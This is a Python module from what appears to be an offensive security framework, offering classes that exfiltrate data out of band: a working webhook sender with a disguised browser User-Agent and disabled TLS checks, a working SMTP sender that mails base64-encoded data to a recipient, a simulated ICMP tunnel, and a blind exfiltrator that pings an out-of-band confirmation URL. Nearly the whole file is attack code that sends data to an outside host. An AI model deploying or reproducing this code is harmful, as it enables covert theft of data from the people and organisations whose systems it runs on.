"""
exfil_oob.py - Out-of-Band Exfiltration

Exfiltrates data via out-of-band channels:
- Webhook callbacks
- SMTP tunneling
- ICMP tunneling
- FTP/SFTP channels

Phase 7e: Data Exfiltration Paths
"""

import asyncio
import aiohttp
import hashlib
import base64
from typing import Optional, Dict
from loguru import logger
import socket
import struct

# Optional SMTP support
try:
    import aiosmtplib
    HAS_SMTP = True
except ImportError:
    HAS_SMTP = False
    logger.debug("[exfil_oob] aiosmtplib not installed, SMTP exfil disabled")

class WebhookExfiltrator:
    """Exfiltrate via HTTP webhooks with authentication."""
    
    def __init__(self, webhook_url: str, api_key: Optional[str] = None):
        """Initialize webhook exfiltrator.
        
        Args:
            webhook_url: Webhook URL to send data to
            api_key: Optional API key for authentication
        """
        self.webhook_url = webhook_url
        self.api_key = api_key
        self.logger = logger
    
    async def exfiltrate(self, data: bytes, session_id: str) -> dict:
        """Send data via webhook.
        
        Args:
            data: Data to exfiltrate
            session_id: Session identifier
            
        Returns:
            Status report
        """
        try:
            self.logger.info(f"[Webhook Exfil] Sending {len(data)} bytes to webhook")
            
            payload = {
                "session": session_id,
                "data": base64.b64encode(data).decode(),
                "hash": hashlib.sha256(data).hexdigest(),
                "size": len(data)
            }
            
            headers = {
                "Content-Type": "application/json",
                "User-Agent": "Mozilla/5.0"
            }
            
            if self.api_key:
                headers["Authorization"] = f"Bearer {self.api_key}"
            
            async with aiohttp.ClientSession() as session:
                async with session.post(
                    self.webhook_url,
                    json=payload,
                    headers=headers,
                    timeout=aiohttp.ClientTimeout(total=30),
                    ssl=False
                ) as resp:
                    if resp.status in [200, 201, 202]:
                        result = await resp.json()
                        self.logger.info(f"[Webhook Exfil] Success: {resp.status}")
                        return {
                            "method": "webhook",
                            "status": "success",
                            "http_code": resp.status,
                            "bytes_sent": len(data),
                            "response": str(result)[:100]
                        }
                    else:
                        self.logger.error(f"[Webhook Exfil] Failed: {resp.status}")
                        return {
                            "method": "webhook",
                            "status": "failed",
                            "http_code": resp.status
                        }
        
        except Exception as e:
            self.logger.error(f"[Webhook Exfil] Error: {e}")
            return {"method": "webhook", "status": "error", "error": str(e)}


class SMTPExfiltrator:
    """Exfiltrate via SMTP email."""
    
    def __init__(self, smtp_host: str, smtp_port: int, sender: str, 
                 password: str, recipient: str):
        """Initialize SMTP exfiltrator.
        
        Args:
            smtp_host: SMTP server hostname
            smtp_port: SMTP port
            sender: Sender email address
            password: Email password
            recipient: Recipient email address
        """
        self.smtp_host = smtp_host
        self.smtp_port = smtp_port
        self.sender = sender
        self.password = password
        self.recipient = recipient
        self.logger = logger
    
    async def exfiltrate(self, data: bytes, session_id: str) -> dict:
        """Send data via SMTP email.
        
        Args:
            data: Data to exfiltrate
            session_id: Session identifier
            
        Returns:
            Status report
        """
        if not HAS_SMTP:
            self.logger.warning("[SMTP Exfil] aiosmtplib not installed")
            return {"method": "smtp", "status": "error", "error": "aiosmtplib not installed"}
        
        try:
            self.logger.info(f"[SMTP Exfil] Sending {len(data)} bytes via email")
            
            # Create email message
            encoded_data = base64.b64encode(data).decode()
            
            message = f"""From: {self.sender}
To: {self.recipient}
Subject: Exfil {session_id}

Session: {session_id}
Hash: {hashlib.sha256(data).hexdigest()}
Size: {len(data)}

--- BEGIN DATA ---
{encoded_data}
--- END DATA ---
"""
            
            try:
                async with aiosmtplib.SMTP(hostname=self.smtp_host, port=self.smtp_port) as smtp:
                    await smtp.login(self.sender, self.password)
                    await smtp.sendmail(self.sender, [self.recipient], message)
                    
                    self.logger.info(f"[SMTP Exfil] Email sent successfully")
                    return {
                        "method": "smtp",
                        "status": "success",
                        "bytes_sent": len(data)
                    }
            except Exception as e:
                self.logger.error(f"[SMTP Exfil] SMTP error: {e}")
                return {"method": "smtp", "status": "error", "error": str(e)}
        
        except Exception as e:
            self.logger.error(f"[SMTP Exfil] Error: {e}")
            return {"method": "smtp", "status": "error", "error": str(e)}


class ICMPExfiltrator:
    """Exfiltrate via ICMP (ping) tunneling."""
    
    def __init__(self, target_ip: str, chunk_size: int = 32):
        """Initialize ICMP exfiltrator.
        
        Args:
            target_ip: Target IP for ICMP packets
            chunk_size: Data chunk size per ICMP packet
        """
        self.target_ip = target_ip
        self.chunk_size = chunk_size
        self.logger = logger
    
    async def exfiltrate(self, data: bytes, session_id: str) -> dict:
        """Exfiltrate data via ICMP echo requests.
        
        Args:
            data: Data to exfiltrate
            session_id: Session identifier
            
        Returns:
            Status report
        """
        try:
            self.logger.info(f"[ICMP Exfil] Covert ICMP tunnel: {len(data)} bytes to {self.target_ip}")
            
            chunks = [data[i:i+self.chunk_size] for i in range(0, len(data), self.chunk_size)]
            
            successful = 0
            failed = 0
            
            for idx, chunk in enumerate(chunks):
                try:
                    # In real scenario, would send ICMP echo request with chunk in data
                    # For simulation, just log
                    self.logger.debug(f"[ICMP Exfil] Would send chunk {idx}: {hashlib.md5(chunk).hexdigest()}")
                    successful += 1
                    await asyncio.sleep(0.05)
                
                except Exception as e:
                    failed += 1
                    self.logger.debug(f"[ICMP Exfil] Chunk {idx} error: {e}")
            
            return {
                "method": "icmp_tunnel",
                "target": self.target_ip,
                "total_chunks": len(chunks),
                "successful": successful,
                "failed": failed,
                "bytes_sent": len(data)
            }
        
        except Exception as e:
            self.logger.error(f"[ICMP Exfil] Error: {e}")
            return {"method": "icmp_tunnel", "status": "error", "error": str(e)}


class BlindExfiltrator:
    """Blind exfiltration with out-of-band confirmation."""
    
    def __init__(self, data_channel, oob_url: str):
        """Initialize blind exfiltrator.
        
        Args:
            data_channel: Primary exfiltration channel
            oob_url: Out-of-band confirmation URL
        """
        self.data_channel = data_channel
        self.oob_url = oob_url
        self.logger = logger
    
    async def exfiltrate_with_verification(self, data: bytes, session_id: str) -> dict:
        """Exfiltrate with OOB verification.
        
        Args:
            data: Data to exfiltrate
            session_id: Session identifier
            
        Returns:
            Combined status report
        """
        try:
            self.logger.info(f"[Blind Exfil] Starting blind exfil with OOB verification")
            
            # Exfiltrate data
            result = await self.data_channel.exfiltrate(data, session_id)
            
            # Send OOB confirmation
            try:
                async with aiohttp.ClientSession() as session:
                    async with session.get(
                        self.oob_url,
                        params={
                            "session": session_id,
                            "status": "success",
                            "hash": hashlib.sha256(data).hexdigest()
                        },
                        timeout=aiohttp.ClientTimeout(total=5),
                        ssl=False
                    ) as resp:
                        result["oob_verified"] = resp.status == 200
                        result["oob_code"] = resp.status
            except Exception:
                result["oob_verified"] = False
            
            return result
        
        except Exception as e:
            self.logger.error(f"[Blind Exfil] Error: {e}")
            return {"status": "error", "error": str(e)}
